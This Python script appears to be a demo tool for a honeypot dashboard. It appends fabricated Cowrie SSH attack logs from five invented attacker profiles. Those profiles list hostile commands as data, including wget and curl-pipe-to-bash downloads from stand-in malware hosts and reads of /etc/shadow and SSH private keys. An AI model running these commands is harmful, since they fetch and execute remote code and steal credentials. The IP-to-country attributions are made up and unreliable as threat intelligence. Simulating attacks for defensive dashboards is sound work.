#!/usr/bin/env python3
"""
Attack Simulation Script
Injects realistic Cowrie-format attack logs from multiple different IPs
into cowrie.json for dashboard demo purposes.
"""

import json
import uuid
import time
import random
import datetime
import os

LOG_FILE = os.path.join(os.path.dirname(__file__), 'cowrie/var/log/cowrie/cowrie.json')

# Simulated attacker IP profiles
ATTACKERS = [
    {
        "ip": "185.220.101.45",
        "label": "Russian Tor Exit Node",
        "usernames": ["root", "admin", "ubuntu"],
        "passwords": ["password", "123456", "admin", "root123"],
        "commands": ["uname -a", "whoami", "cat /etc/passwd", "wget http://malware.ru/bot.sh", "chmod +x bot.sh", "./bot.sh"]
    },
    {
        "ip": "45.33.32.156",
        "label": "Chinese Scanner (Linode)",
        "usernames": ["root", "pi", "oracle", "postgres"],
        "passwords": ["raspberry", "toor", "admin123", "p@ssw0rd"],
        "commands": ["ls -la", "ps aux", "netstat -an", "ifconfig", "crontab -l"]
    },
    {
        "ip": "103.75.190.8",
        "label": "Vietnam Botnet",
        "usernames": ["ubuntu", "ec2-user", "centos", "root"],
        "passwords": ["ubuntu", "ec2", "changeme", "password1"],
        "commands": ["id", "hostname", "cat /proc/cpuinfo", "curl http://c2server.xyz/payload | bash"]
    },
    {
        "ip": "194.165.16.72",
        "label": "Netherlands Attacker",
        "usernames": ["admin", "root", "support", "test"],
        "passwords": ["support", "test123", "admin@123", "qwerty"],
        "commands": ["uname -r", "cat /etc/shadow", "sudo su -", "adduser hacker", "chmod 777 /etc"]
    },
    {
        "ip": "91.240.118.222",
        "label": "Romanian Hacker Group",
        "usernames": ["root", "administrator", "ftp", "www"],
        "passwords": ["ftp123", "www", "secret", "letmein"],
        "commands": ["ssh-keygen -t rsa", "cat ~/.ssh/id_rsa", "scp root@192.168.1.1:/etc/passwd ."]
    }
]

SENSOR = "honeypot-VMware-Virtual-Platform"
UUID = "4f4b7fa8-366c-11f1-b849-000c299b200b"

def now_ts(offset_seconds=0):
    dt = datetime.datetime.utcnow() - datetime.timedelta(seconds=offset_seconds)
    return dt.strftime('%Y-%m-%dT%H:%M:%S.%f') + 'Z'

def make_session():
    return ''.join(random.choices('0123456789abcdef', k=12))

def write_entry(entry):
    with open(LOG_FILE, 'a') as f:
        f.write(json.dumps(entry) + '\n')

def simulate_attacker(attacker, time_offset):
    """Generate a full attack session for one attacker IP"""
    ip = attacker["ip"]
    port = random.randint(40000, 60000)
    session = make_session()
    entries = []
    t = time_offset

    # Connection
    entries.append({
        "eventid": "cowrie.session.connect",
        "src_ip": ip, "src_port": port,
        "dst_ip": "192.168.1.100", "dst_port": 2222,
        "session": session, "protocol": "ssh",
        "message": f"New connection: {ip}:{port}",
        "sensor": SENSOR, "uuid": UUID,
        "timestamp": now_ts(t)
    })
    t -= 1

    # Client version
    entries.append({
        "eventid": "cowrie.client.version",
        "version": random.choice(["SSH-2.0-libssh_0.10.6", "SSH-2.0-OpenSSH_8.2", "SSH-2.0-PuTTY_0.78"]),
        "session": session, "src_ip": ip, "protocol": "ssh",
        "message": "Remote SSH version",
        "sensor": SENSOR, "uuid": UUID,
        "timestamp": now_ts(t)
    })
    t -= 1

    # Login attempts (failed)
    num_fails = random.randint(3, 8)
    for i in range(num_fails):
        username = random.choice(attacker["usernames"])
        password = random.choice(attacker["passwords"])
        entries.append({
            "eventid": "cowrie.login.failed",
            "username": username, "password": password,
            "src_ip": ip, "session": session, "protocol": "ssh",
            "message": f"login attempt [{username}/{password}] failed",
            "sensor": SENSOR, "uuid": UUID,
            "timestamp": now_ts(t)
        })
        t -= 2

    # Successful login
    username = random.choice(attacker["usernames"])
    password = random.choice(attacker["passwords"])
    entries.append({
        "eventid": "cowrie.login.success",
        "username": username, "password": password,
        "src_ip": ip, "session": session, "protocol": "ssh",
        "message": f"login attempt [{username}/{password}] succeeded",
        "sensor": SENSOR, "uuid": UUID,
        "timestamp": now_ts(t)
    })
    t -= 2

    # Commands executed
    for cmd in attacker["commands"]:
        entries.append({
            "eventid": "cowrie.command.input",
            "input": cmd,
            "src_ip": ip, "session": session, "protocol": "ssh",
            "message": f"CMD: {cmd}",
            "sensor": SENSOR, "uuid": UUID,
            "timestamp": now_ts(t)
        })
        t -= 3

    # Session closed
    entries.append({
        "eventid": "cowrie.session.closed",
        "duration": str(random.randint(10, 120)),
        "src_ip": ip, "session": session, "protocol": "ssh",
        "message": "Connection lost",
        "sensor": SENSOR, "uuid": UUID,
        "timestamp": now_ts(t)
    })

    return entries

def main():
    print("=" * 60)
    print("  🎭 Honeypot Attack Simulator")
    print("  Injecting multi-IP attacks into cowrie.json...")
    print("=" * 60)
    print()

    # Ensure log exists
    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)

    total_entries = 0
    time_offset = 3600  # start 1 hour ago, come forward in time

    for attacker in ATTACKERS:
        time_offset -= random.randint(400, 600)
        print(f"  🌐 Simulating: {attacker['ip']} ({attacker['label']})")

        entries = simulate_attacker(attacker, time_offset)
        for entry in entries:
            write_entry(entry)
            total_entries += 1

        # Simulate a second session from same attacker
        time_offset -= random.randint(100, 200)
        entries2 = simulate_attacker(attacker, time_offset)
        for entry in entries2:
            write_entry(entry)
            total_entries += 1

        print(f"     ✅ {len(entries) + len(entries2)} log entries injected")

    print()
    print(f"  Total entries injected: {total_entries}")
    print()
    print("  ✅ Done! Refresh your dashboard to see multiple attacker IPs:")
    print("  👉 http://localhost:3000/admin.html")
    print()

if __name__ == "__main__":
    main()
